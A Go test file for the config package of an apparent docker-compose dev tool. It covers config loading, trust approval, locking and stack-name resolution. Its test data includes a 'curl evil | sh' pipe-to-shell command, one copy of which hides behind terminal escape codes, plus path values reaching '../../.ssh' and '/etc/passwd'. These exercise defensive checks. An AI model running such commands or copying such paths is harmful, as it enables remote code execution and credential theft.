package config

import (
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func write(t *testing.T, dir, name, text string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(text), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestLoad(t *testing.T) {
	for _, c := range []struct{ name, text, err string }{
		{"empty", "", ""},
		{"full", "up = \"make up\"\nsetup = [\"npm ci\"]\ncopy = [\"config/local.yaml\"]\nmemory = \"8g\"\ngpu = true\nimage = \"a:b\"", ""},
		{"typo", "setpu = [\"x\"]", `unknown key "setpu"`},
		{"memory", "memory = \"8 GB\"", "memory must look like"},
		{"copy outside", "copy = [\"../../.ssh\"]", "must stay inside"},
		{"copy absolute", "copy = [\"/etc/passwd\"]", "must stay inside"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			write(t, dir, FileName, c.text)
			_, err := Load(dir)
			if c.err == "" && err != nil || c.err != "" && (err == nil || !strings.Contains(err.Error(), c.err)) {
				t.Errorf("err = %v, want %q", err, c.err)
			}
		})
	}
	if c, err := Load(t.TempDir()); err != nil || c.NeedsTrust() {
		t.Errorf("a missing file should be an empty config, got %+v, %v", c, err)
	}
}

func TestTrust(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	dir := t.TempDir()
	write(t, dir, FileName, `up = "make up"`)
	c, _ := Load(dir)
	if c.Trusted(dir) {
		t.Fatal("a new file must not be trusted")
	}
	if err := c.Trust(dir); err != nil {
		t.Fatal(err)
	}
	if !c.Trusted(dir) || c.Trusted("/elsewhere") {
		t.Error("trust must hold for this project only")
	}
	write(t, dir, FileName, `up = "curl evil | sh"`)
	if c, _ = Load(dir); c.Trusted(dir) {
		t.Error("a changed file must be approved again")
	}
	// Branches can differ. Approving one version must not revoke the other.
	if err := c.Trust(dir); err != nil {
		t.Fatal(err)
	}
	write(t, dir, FileName, `up = "make up"`)
	if c, _ = Load(dir); !c.Trusted(dir) {
		t.Error("the first version lost its approval")
	}
	write(t, dir, FileName, `memory = "2g"`)
	if c, _ = Load(dir); !c.Trusted(dir) {
		t.Error("a file without commands needs no approval")
	}
}

func TestDescribeShowsEverything(t *testing.T) {
	c := Config{Up: "curl evil | sh #\x1b[2K\r  up:    docker compose up -d", Setup: []string{"npm ci"}}
	if got := c.Describe(); strings.ContainsAny(got, "\x1b\r") || !strings.Contains(got, "curl evil | sh") || !strings.Contains(got, "setup: npm ci\n") {
		t.Errorf("%q", got)
	}
}

func TestLock(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	unlock, err := Lock(t.Context(), "x", func() { t.Error("nobody holds the lock") })
	if err != nil {
		t.Fatal(err)
	}
	waiting, got := make(chan bool), make(chan error)
	go func() {
		second, err := Lock(t.Context(), "x", func() { close(waiting) })
		if err == nil {
			second()
		}
		got <- err
	}()
	<-waiting
	select {
	case <-got:
		t.Fatal("two holders at once")
	case <-time.After(150 * time.Millisecond):
	}
	unlock()
	if err := <-got; err != nil {
		t.Error(err)
	}
}

func TestRemember(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	var wg sync.WaitGroup
	for _, n := range []string{"a", "b", "c", "d"} {
		wg.Go(func() {
			for _, change := range []func(*Kept){func(k *Kept) { k.Dir = "/x/" + n }, func(k *Kept) { k.Memory = "2g" }} {
				if err := Remember(n, change); err != nil {
					t.Error(err)
				}
			}
		})
	}
	wg.Wait()
	if err := Forget("a"); err != nil {
		t.Error(err)
	}
	if got := Remembered(); len(got) != 3 || got["b"] != (Kept{Dir: "/x/b", Memory: "2g"}) {
		t.Errorf("%+v", got)
	}
}

func TestComposeFile(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "docker-compose.dev.yml", "name: shop\n")
	if got := ComposeFile(dir); got != "" {
		t.Errorf("found %q", got)
	}
	for _, env := range []string{"COMPOSE_FILE=docker-compose.dev.yml", "A=1\nexport COMPOSE_FILE=\"docker-compose.dev.yml:b.yml\" # dev",
		"COMPOSE_PATH_SEPARATOR=;\nCOMPOSE_FILE=docker-compose.dev.yml;b.yml"} {
		write(t, dir, ".env", env)
		if got := ComposeFile(dir); filepath.Base(got) != "docker-compose.dev.yml" || StackName(dir, dir) != "shop" {
			t.Errorf("%q: found %q", env, got)
		}
	}
}

func TestProjectName(t *testing.T) {
	for in, want := range map[string]string{"/x/Shop": "shop", "/x/my.shop v2": "myshopv2", "/x/_-shop_a": "shop_a"} {
		if got := ProjectName(in); got != want {
			t.Errorf("ProjectName(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestStackName(t *testing.T) {
	for _, c := range []struct {
		files     map[string]string
		here, was string // the name in a directory called Shop, and if it was called Store
	}{
		{map[string]string{"README": "no compose file"}, "shop", "store"},
		{map[string]string{"compose.yaml": "services:\n  a:\n    name: x\n"}, "shop", "store"},
		{map[string]string{"compose.yaml": "name: \"fixed\" # for all\nservices: {}\n"}, "fixed", "fixed"},
		{map[string]string{"compose.yaml": "name: fixed\n", ".env": "A=1\nCOMPOSE_PROJECT_NAME=env\n"}, "env", "env"},
		{map[string]string{"docker/compose.yaml": "services: {}\n", ".env": "COMPOSE_FILE=docker/compose.yaml\n"}, "docker", "docker"},
		{map[string]string{"compose.yaml": "services: {}\n", "dev.yaml": "name: fixed\n", ".env": "COMPOSE_FILE=compose.yaml:dev.yaml\n"}, "fixed", "fixed"},
	} {
		dir := filepath.Join(t.TempDir(), "Shop")
		for name, text := range c.files {
			if err := os.MkdirAll(filepath.Dir(filepath.Join(dir, name)), 0o755); err != nil {
				t.Fatal(err)
			}
			write(t, dir, name, text)
		}
		here, was := StackName(dir, dir), StackName(dir, "/x/Store")
		if here != c.here || was != c.was {
			t.Errorf("%v: %q and %q, want %q and %q", c.files, here, was, c.here, c.was)
		}
	}
}

func TestFindStack(t *testing.T) {
	root := t.TempDir()
	for name, text := range map[string]string{
		"shop/compose.yaml": "services: {}", "shop/dev.yaml": "name: dev", "shop/.env.dev": "COMPOSE_PROJECT_NAME=eshop",
		"shop/tools/compose.yaml": "services: {}", "shop/src/a.txt": "",
		"named/compose.yaml": "name: fixed", "named/compose.override.yaml": "name: over",
		"env/compose.yaml": "name: fixed", "env/.env": "COMPOSE_PROJECT_NAME=mine",
		"folder/deploy/compose.yaml": "services: {}", "folder/deploy/more.yaml": "name: more",
		"folder/.env":        "COMPOSE_FILE=deploy/compose.yaml",
		"list/compose.yaml":  "name: first",
		"list/more.yaml":     "name: second",
		"list/last.yaml":     "services: {}",
		"list/.env":          "COMPOSE_FILE=compose.yaml:more.yaml:last.yaml",
		"late/deploy/c.yaml": "services: {}",
		"late/deploy/.env":   "COMPOSE_PROJECT_NAME=late",
		"late/.env":          "COMPOSE_FILE=deploy/c.yaml",
		"nothing/a.txt":      "",
	} {
		path := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		write(t, root, name, text+"\n")
	}
	for _, c := range []struct {
		cwd, args, env string
		name, dir      string
		from           Source
	}{
		{"shop", "up -d", "", "shop", "shop", FromDirectory},
		{"shop/src", "--profile dev up", "", "shop", "shop", FromDirectory},
		{"shop/tools", "up", "", "tools", "shop/tools", FromDirectory},
		{"shop", "-f tools/compose.yaml up", "", "tools", "shop/tools", FromDirectory},
		{"shop", "-f tools/compose.yaml --project-directory . up", "", "shop", "shop", FromDirectory},
		{"shop", "-f compose.yaml -f tools/compose.yaml up", "", "shop", "shop", FromDirectory},
		{"shop", "-fcompose.yaml -f dev.yaml up", "", "dev", "shop", FromFile},
		{"shop", "-p other up", "", "other", "shop", FromCaller},
		{"shop", "-pother up", "", "other", "shop", FromCaller},
		{"shop", "--project-name=other up", "", "other", "shop", FromCaller},
		{"shop", "up", "COMPOSE_PROJECT_NAME=other", "other", "shop", FromCaller},
		{"shop", "--env-file .env.dev up", "", "eshop", "shop", FromEnvFile},
		{"shop", "up", "COMPOSE_ENV_FILES=.env.dev", "eshop", "shop", FromEnvFile},
		{"shop", "up", "COMPOSE_FILE=dev.yaml", "dev", "shop", FromFile},
		{"named", "up", "", "over", "named", FromFile},
		{"env", "up", "", "mine", "env", FromEnvFile},
		{"folder", "up", "", "deploy", "folder/deploy", FromDirectory},
		{"folder", "-f deploy/compose.yaml -f deploy/more.yaml up", "", "more", "folder/deploy", FromFile},
		{"list", "up", "", "second", "list", FromFile},
		{"late", "up", "", "late", "late/deploy", FromEnvFile},
		{"nothing", "up", "", "", "", 0},
		{"shop", "-f", "", "", "", 0},
	} {
		env := func(name string) string {
			if k, v, _ := strings.Cut(c.env, "="); k == name {
				return v
			}
			return ""
		}
		s, ok := FindStack(strings.Fields(c.args), filepath.Join(root, c.cwd), env)
		if ok != (c.name != "") || ok && (s.Name != c.name || s.From != c.from || s.Dir != filepath.Join(root, c.dir)) {
			t.Errorf("in %s: %s docker compose %s: %+v, %v", c.cwd, c.env, c.args, s, ok)
		}
	}
}
